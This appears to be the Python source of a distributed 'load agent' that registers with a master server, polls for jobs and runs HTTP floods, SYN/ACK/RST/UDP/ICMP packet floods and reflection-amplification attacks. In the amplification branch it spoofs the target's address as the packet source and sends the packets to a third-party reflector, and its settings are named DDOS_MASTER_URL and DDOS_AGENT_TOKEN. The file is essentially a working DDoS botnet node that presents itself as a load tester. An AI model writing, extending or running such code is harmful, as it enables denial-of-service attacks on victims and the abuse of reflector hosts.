"""Distributed load agent.

Registers with a master over HTTP, long-polls for jobs, then runs the local
packet or HTTP engine. The master only coordinates; traffic leaves from this
host's address.
"""

from __future__ import annotations

import argparse
import asyncio
import os
import socket
import time
import traceback
from typing import Any

import aiohttp

from core.session import Session
from engines.http import HttpJob
from engines.http import run_job as run_http
from engines.packet import make_job, resolve_ipv4
from engines.packet import run_job as run_packet
from engines.packet.runner import AMP_SERVICES
from utils.packet import PacketCrafter

HTTP_SCENARIOS = {"http", "http_flood", "http-flood"}
PACKET_SCENARIOS = {
    "syn_flood",
    "syn-flood",
    "ack_flood",
    "ack-flood",
    "rst_flood",
    "rst-flood",
    "udp_flood",
    "udp-flood",
    "icmp_flood",
    "icmp-flood",
    *AMP_SERVICES,
}


class Agent:
    def __init__(self, master: str, token: str, agent_id: str) -> None:
        self.master = master.rstrip("/")
        self.token = token
        self.agent_id = agent_id
        self.headers = {"Authorization": f"Bearer {token}"}
        self.session: Session | None = None

    async def register(self, client: aiohttp.ClientSession) -> None:
        payload = {"agent_id": self.agent_id, "capacity": {"cpus": os.cpu_count()}}
        while True:
            try:
                async with client.post(f"{self.master}/v1/agents/register", json=payload, headers=self.headers) as resp:
                    if resp.status < 400:
                        print(f"registered as {self.agent_id}", flush=True)
                        return
                    print(f"register failed: HTTP {resp.status}", flush=True)
            except aiohttp.ClientError as exc:
                print(f"master unreachable: {exc}", flush=True)
            await asyncio.sleep(2)

    async def report(self, client: aiohttp.ClientSession, **stats: Any) -> None:
        try:
            async with client.post(
                f"{self.master}/v1/agents/{self.agent_id}/stats", json=stats, headers=self.headers
            ) as resp:
                if resp.status >= 400:
                    pass
        except aiohttp.ClientError:
            pass

    async def run_job(self, client: aiohttp.ClientSession, job: dict[str, Any]) -> None:
        start_at = float(job.get("start_at") or time.time())
        delay = start_at - time.time()
        if delay > 0:
            await asyncio.sleep(delay)
        scenario = str(job["scenario"]).lower()
        target = str(job["target"])
        settings = dict(job.get("settings") or {})
        session = Session(module=scenario, target=target, mode="distributed")
        self.session = session
        session.start()
        task: asyncio.Task | None = None
        stats_task: asyncio.Task | None = None
        try:
            if scenario in HTTP_SCENARIOS:
                url = target if target.startswith(("http://", "https://")) else f"http://{target}"
                http_job = HttpJob(
                    url=url,
                    method=settings.get("method", "GET"),
                    path=settings.get("path", "/"),
                    rate=int(job.get("rate") or 100),
                    concurrent=int(job.get("concurrent") or 20),
                    workers=min(2, os.cpu_count() or 1),
                    mode=settings.get("mode", "request"),
                    http2=bool(settings.get("http2")),
                    verify_tls=not bool(settings.get("insecure")),
                    max_requests=int(job.get("max_requests") or 0),
                    duration=float(job.get("duration") or 0),
                    headers=settings.get("headers") or {},
                )
                task = asyncio.create_task(run_http(session, http_job))
            else:
                ok, reason = PacketCrafter.ensure_privileges()
                if not ok:
                    raise RuntimeError(reason)
                vector = {
                    "syn_flood": "syn",
                    "ack_flood": "ack",
                    "rst_flood": "rst",
                    "udp_flood": "udp",
                    "icmp_flood": "icmp",
                }.get(scenario.replace("-", "_"), scenario.replace("-", "_"))
                if vector in AMP_SERVICES:
                    job_target = resolve_ipv4(target)
                    reflector = str(settings.get("reflector_ip") or "")
                    packet_job = make_job(
                        vector=vector,
                        target_ip=resolve_ipv4(reflector),
                        port=int(settings.get("reflector_port") or AMP_SERVICES[vector]),
                        source_ip=job_target,
                        spoof=True,
                        rate=int(job.get("rate") or 100),
                        workers=2,
                        max_packets=int(job.get("max_requests") or 0),
                        duration=float(job.get("duration") or 0),
                        qname=str(settings.get("qname") or ""),
                    )
                else:
                    host, port = target, int(settings.get("port") or 0)
                    if ":" in target and target.rsplit(":", 1)[-1].isdigit():
                        host, port_text = target.rsplit(":", 1)
                        port = int(port_text)
                    packet_job = make_job(
                        vector=vector,
                        target_ip=resolve_ipv4(host),
                        port=port or (53 if vector == "udp_flood" else 443),
                        rate=int(job.get("rate") or 100),
                        workers=2,
                        spoof=bool(settings.get("spoof")),
                        source_ip=settings.get("source_ip"),
                        payload_size=int(settings.get("packet_size") or 64),
                        max_packets=int(job.get("max_requests") or 0),
                        duration=float(job.get("duration") or 0),
                    )
                task = asyncio.create_task(run_packet(session, packet_job))

            async def pump() -> None:
                while task is not None and not task.done():
                    histogram = session._latency_hist
                    await self.report(
                        client,
                        attempts=session.stats.requests_attempted,
                        success=session.stats.passed_count,
                        errors=session.stats.errors,
                        p95=histogram.pct(95) if histogram is not None else 0.0,
                    )
                    await asyncio.sleep(0.5)

            stats_task = asyncio.create_task(pump())
            while task is not None and not task.done():
                remaining = float(job.get("duration") or 0) - session.duration
                if job.get("max_requests") and session.stats.requests_attempted >= int(job["max_requests"]):
                    session.stop()
                command = await self._poll_once(client)
                if command and command.get("stop"):
                    session.stop()
                    break
                if remaining <= -2:
                    session.stop()
                    break
                await asyncio.sleep(0.2)
            assert task is not None
            await asyncio.wait_for(task, timeout=10)
        except Exception:
            print(f"job failed on {self.agent_id}\n{traceback.format_exc()}", flush=True)
            session.fail("agent job failed")
        finally:
            session.stop()
            if stats_task:
                stats_task.cancel()
                await asyncio.gather(stats_task, return_exceptions=True)
            histogram = session._latency_hist
            await self.report(
                client,
                attempts=session.stats.requests_attempted,
                success=session.stats.passed_count,
                errors=session.stats.errors,
                p95=histogram.pct(95) if histogram is not None else 0.0,
                final=True,
            )
            self.session = None

    async def _poll_once(self, client: aiohttp.ClientSession) -> dict[str, Any] | None:
        try:
            async with client.get(f"{self.master}/v1/agents/{self.agent_id}/poll", headers=self.headers) as response:
                if response.status >= 400:
                    return None
                return await response.json()
        except (aiohttp.ClientError, TimeoutError):
            return None

    async def loop(self) -> None:
        timeout = aiohttp.ClientTimeout(total=30, connect=5)
        async with aiohttp.ClientSession(timeout=timeout) as client:
            await self.register(client)
            while True:
                if self.session is not None:
                    await asyncio.sleep(0.5)
                    continue
                command = await self._poll_once(client)
                if not command:
                    await self.report(client, attempts=0, success=0, errors=0, p95=0.0, idle=True)
                    continue
                if command.get("job"):
                    await self.run_job(client, command["job"])


def main() -> None:
    parser = argparse.ArgumentParser(description="Distributed load agent")
    parser.add_argument("--master", default=os.environ.get("DDOS_MASTER_URL", "http://127.0.0.1:8090"))
    parser.add_argument("--token", default=os.environ.get("DDOS_AGENT_TOKEN", ""))
    parser.add_argument("--id", default=os.environ.get("DDOS_AGENT_ID") or socket.gethostname())
    args = parser.parse_args()
    if not args.token:
        parser.error("--token or DDOS_AGENT_TOKEN is required")
    try:
        asyncio.run(Agent(args.master, args.token, args.id).loop())
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
